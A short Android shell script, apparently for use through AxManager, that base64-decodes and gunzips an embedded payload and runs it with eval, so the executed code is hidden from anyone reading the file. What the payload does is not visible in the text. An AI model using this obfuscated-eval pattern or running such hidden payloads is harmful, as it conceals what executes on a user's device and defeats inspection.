#!/system/bin/sh
tool="${AXERONDIR:?Jalankan skrip ini lewat AxManager}/bin/busybox"
encoded=$("$tool" base64 -d <<'PAYLOAD' | "$tool" gzip -dc
H4sIAAAAAAAC/1NW1C+uLC5JzdVPyszTL87g4kqtSE1WKM5QUFKpNlDV16rVL04tKstMTtUrzlBS
KEotLskvSuUCAFp1t583AAAA
PAYLOAD
) || exit 1
[ -n "$encoded" ] || exit 1
eval "$encoded"
